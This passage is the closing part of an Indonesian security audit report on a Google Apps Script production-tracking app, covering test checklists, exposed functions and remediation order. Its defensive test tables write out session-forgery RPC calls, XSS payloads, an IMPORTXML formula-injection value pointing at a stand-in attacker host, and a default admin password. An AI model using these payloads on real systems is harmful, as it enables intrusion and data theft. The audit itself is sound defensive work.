- [ ] Ada backup dan prosedur restore yang diuji.
- [ ] Ada alert untuk error/timeout/quota.

---

## 14. Checklist Pengujian

### 14.1 Keamanan RPC

| # | Tes | Langkah | Hasil yang diharapkan |
|---|---|---|---|
| T-01 | Panggil `getSheetData` | Buka console di halaman app, jalankan `google.script.run.getSheetData('USERS')` | Gagal: fungsi tidak ditemukan/private. |
| T-02 | Panggil `createSession` | `google.script.run.createSession({id:'U-ADMIN', name:'x', role:'ADMIN'})` | Gagal; tidak ada token yang dikembalikan. |
| T-03 | Panggil `setCache` | `google.script.run.setCache('SESSION_x', {role:'ADMIN'}, 3600)` | Gagal. |
| T-04 | Panggil `appendRow` | `google.script.run.appendRow('USERS', [...])` | Gagal; tidak ada baris baru. |
| T-05 | Panggil `installDatabase` | `google.script.run.installDatabase()` | Gagal atau fungsi dihapus dari deployment. |
| T-06 | Panggil `debugULLControlLog` | `google.script.run.debugULLControlLog()` | Gagal; tidak ada log internal yang bocor. |
| T-07 | Panggil endpoint dengan role salah | Login OPERATOR, panggil endpoint ADMIN | Ditolak `Unauthorized Access`. |
| T-08 | Panggil tanpa token | `google.script.run.getDashboardData(null)` | Ditolak `Unauthenticated`. |
| T-09 | Panggil dengan token palsu | Token random | Ditolak `Sesi telah berakhir`. |
| T-10 | Panggil `changeProductionStatus` dengan status arbitrer | `('HACKED')` | Ditolak validasi. |

### 14.2 Autentikasi dan session

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-11 | Login dengan `admin@kompl.com` / `admin123` setelah rotasi | Gagal. |
| T-12 | Login email tidak terdaftar vs password salah | Pesan sama; tidak ada enumeration. |
| T-13 | Login akun nonaktif | Pesan sama dengan kredensial salah; log internal mencatat alasan. |
| T-14 | 5 kali password salah | Lockout/delay; akun tidak dapat di-DoS permanen. |
| T-15 | Logout | Token langsung invalid. |
| T-16 | Session expiry | Setelah TTL, request ditolak dan client logout. |
| T-17 | Ganti password user | Semua session lama user tersebut invalid. |
| T-18 | Nonaktifkan user | Session aktif langsung invalid. |
| T-19 | Role mismatch di halaman login | Ditolak tanpa membocorkan role sebenarnya. |

### 14.3 XSS dan formula injection

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-20 | WO Number `<img src=x onerror=alert(1)>` | Tidak ada eksekusi; teks ter-escape. |
| T-21 | WO Number `');alert(1);//` pada tombol Delete | Tidak ada eksekusi; event delegation aman. |
| T-22 | Article Name `<svg onload=alert(1)>` | Tidak ada eksekusi di `ULLControl`. |
| T-23 | WO Number `=IMPORTXML("http://attacker","//x")` | Tersimpan sebagai teks, bukan formula. |
| T-24 | WO Number `+1+1` / `-1-1` / `@SUM(1,1)` | Tersimpan sebagai teks. |
| T-25 | WO Number dengan newline/tab/CR | Ditolak atau dinormalisasi; tidak memecah sel. |
| T-26 | WO Number 10.000 karakter | Ditolak dengan pesan validasi. |

### 14.4 Integritas data

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-27 | Dua sesi WO sama di hari sama | Dua baris `HISTORY_SUMMARY`; total tidak tertimpa. |
| T-28 | Start WO B saat WO A RUNNING | Ditolak; WO A tetap RUNNING. |
| T-29 | Start WO yang sama saat RUNNING | Ditolak duplicate. |
| T-30 | Correction 1 ULL | Log asli ditandai void, `ORIGINAL_LOG_ID` terisi, total berkurang tepat sekali. |
| T-31 | Correction dengan qty melebihi total | Ditolak. |
| T-32 | Arsip log lalu sync WO | Total tidak double-count; history/chart tetap konsisten. |
| T-33 | Dua operator process ULL bersamaan | Lock serializes; total dan log konsisten. |
| T-34 | Request ID sama dikirim dua kali | Hanya satu log; yang kedua ditolak/idempotent. |
| T-35 | Koneksi putus setelah append log | Tidak ada total “setengah jadi”; rekonsiliasi memperbaiki. |
| T-36 | `updateRow` pada sheet kosong | Gagal jelas, bukan menulis tanpa header. |

### 14.5 Performa dan kuota

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-37 | 50.000 baris `PRODUCTION_LOG` | Dashboard <2 detik; tidak timeout. |
| T-38 | 10 client polling bersamaan | Tidak ada error 30 simultaneous executions. |
| T-39 | Cache WO >100 KB | Fallback ke sheet, bukan error total. |
| T-40 | 100 update berturut-turut | Waktu linear wajar; tidak ada `flush` berlebihan. |
| T-41 | Tab hidden 5 menit | Polling berhenti/melambat; tidak ada request sia-sia. |
| T-42 | Server error/network down | Backoff, pesan jelas, tidak membanjiri server. |
| T-43 | Buka history dengan filter tanggal | Hanya membaca rentang yang dibutuhkan (setelah optimasi). |

### 14.6 Deployment dan konfigurasi

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-44 | Buka URL dengan akun di luar domain | Ditolak. |
| T-45 | Buka URL tanpa login (incognito) | Ditolak. |
| T-46 | Embed di iframe pihak ketiga | Ditolak (frame-ancestors/XFO). |
| T-47 | Project OAuth Scopes | Hanya scope yang dideklarasikan. |
| T-48 | `SPREADSHEET_ID` salah | Gagal jelas; tidak menulis ke sheet lain. |
| T-49 | Deployment lama | Sudah di-revoke/tidak dipakai. |
| T-50 | Backup/restore | Data dan audit log kembali utuh. |

### 14.7 Regresi fungsional

| # | Tes | Hasil yang diharapkan |
|---|---|---|
| T-51 | Login ADMIN/OPERATOR/MONITORING | Berhasil sesuai role. |
| T-52 | Register/edit/delete WO | Berhasil; validasi dan audit benar. |
| T-53 | Start/end/complete/change model | Status dan history konsisten. |
| T-54 | Process/add/reprocess ULL | Stok, total, log, dan history konsisten. |
| T-55 | Daily/overall/WO history | Data dan filter benar. |
| T-56 | Chart hourly/daily/weekly/monthly/yearly | Label dan nilai benar. |
| T-57 | Export/print (jika ada) | Tidak ada data hilang. |
| T-58 | Mobile viewport | UI tetap usable. |

---

## 15. Lampiran

### 15.1 Fungsi top-level yang terekpos

Project memiliki **88 fungsi top-level** saat audit. Semua dapat dipanggil melalui `google.script.run` kecuali yang nanti diberi suffix `_`. Kelompok yang paling berbahaya:

| Kelompok | Contoh | Risiko |
|---|---|---|
| Session/auth internal | `createSession`, `validateSession`, `checkSessionFast`, `destroySession`, `generateSessionToken` | Pembuatan/pemalsuan session, bypass login. |
| Cache internal | `getCache`, `setCache`, `removeCache`, `getDataVersionInternal`, `incrementDataVersion` | Forgery session/flag, manipulasi polling. |
| Database internal | `getSheet`, `getSheetData`, `appendRow`, `appendRows`, `updateRow`, `getConfig`, `getConfigValue`, `withLock` | Baca/tulis seluruh sheet, termasuk `USERS`; lock abuse. |
| Setup/admin | `installDatabase`, `changeUserPassword`, `debugULLControlLog`, `reconcileGhostProductions`, `syncWOActuals`, `migrateToWOMaster` | Re-seed default admin, penutupan produksi, migrasi data, debug leak. |
| Utility | `sanitize`, `sanitizeNumber`, `toNumber`, `generateId`, `formatTz`, `getNow` | Bukan data sensitif, tetapi menambah permukaan dan membingungkan. |
| Bisnis | `doLogin`, `startProduction`, `processULL`, `correctULL`, `getWOHistory`, dll. | Tetap perlu `securityCheck`; bukan masalah selama validasi benar. |

**Aturan praktis:** hanya fungsi yang benar-benar dipanggil client yang boleh tanpa suffix `_`. Semua sisanya private.

### 15.2 Contoh perintah pemeriksaan cepat

```bash
# Daftar semua fungsi top-level
rg -n "^function\s+[A-Za-z0-9_]+" --glob "*.js"

# Cari catch kosong / catch tanpa log
rg -n -U "catch\s*\([^)]*\)\s*\{\s*(//[^\n]*\s*)?\}" --glob "*.js"

# Cari setValue/flush di dalam loop (perlu review manual)
rg -n "setValue|flush\(" --glob "*.js"

# Cari akses sheet berulang
rg -n "getSheetData|getRange|getValues" --glob "*.js"

# Cari innerHTML tanpa escape
rg -n "innerHTML\s*=" --glob "*.html"
```

### 15.3 Referensi resmi

- Apps Script quotas: https://developers.google.com/apps-script/guides/services/quotas
- `google.script.run` dan private functions: https://developers.google.com/apps-script/guides/html/communication
- `google.script.run` reference (Date restriction): https://developers.google.com/apps-script/guides/html/reference/run
- CacheService limits: https://developers.google.com/apps-script/reference/cache/cache
- Manifest dan `oauthScopes`: https://developers.google.com/apps-script/manifest
- OAuth scopes: https://developers.google.com/apps-script/concepts/scopes
- Web app permissions: https://developers.google.com/apps-script/guides/web
- `XFrameOptionsMode`: https://developers.google.com/apps-script/reference/html/x-frame-options-mode
- Spreadsheet `setValue`/`setValues` (formula interpretation): https://developers.google.com/apps-script/reference/spreadsheet/range

### 15.4 Batasan laporan ini

- Audit dilakukan secara statis; tidak ada akses ke spreadsheet produksi, deployment nyata, atau data user.
- Temuan RPC didasarkan pada perilaku resmi `google.script.run`; eksploitasi aktual memerlukan akses ke URL web app.
- Nomor baris dapat berubah setelah refactor.
- Tidak ada uji penetrasi, load test, atau review kepatuhan formal.
- Laporan ini tidak menggantikan backup, monitoring, dan prosedur operasional.

### 15.5 Kesimpulan

Aplikasi ini memiliki fondasi fungsional yang cukup baik: modul terpisah, RBAC, lock, cache, dan audit log. Namun, satu keputusan arsitektural — **mengekspos seluruh fungsi top-level melalui `google.script.run`** — membatalkan hampir semua kontrol tersebut. Selama `createSession`, `getSheetData`, `appendRow`, dan `updateRow` dapat dipanggil dari browser, tidak ada gunanya memperkuat login, password, atau UI.

Urutan perbaikan yang paling rasional:

1. **Tutup akses dan RPC surface** (P0-1, P0-2).
2. **Hapus kredensial default dan cabut session lama** (P0-3, P0-4).
3. **Perbaiki XSS/formula injection dan silent failure** (P0-5 sampai P0-7).
4. **Perbaiki integritas data** (P0-8 sampai P0-10, P1-1, P1-2).
5. **Optimalkan performa** (P1-3 sampai P1-7).
6. **Bangun fondasi jangka panjang** (P2).

Setelah P0 selesai, aplikasi setidaknya layak dipakai secara terbatas di lingkungan internal. Setelah P1 selesai, aplikasi dapat menangani volume harian dengan lebih aman dan stabil. P2 adalah investasi agar aplikasi tidak kembali ke kondisi rentan saat fitur bertambah.

---

**Akhir laporan.** Tidak ada source code yang diubah selama audit ini. Satu-satunya file baru adalah `AUDIT_REPORT.md`.
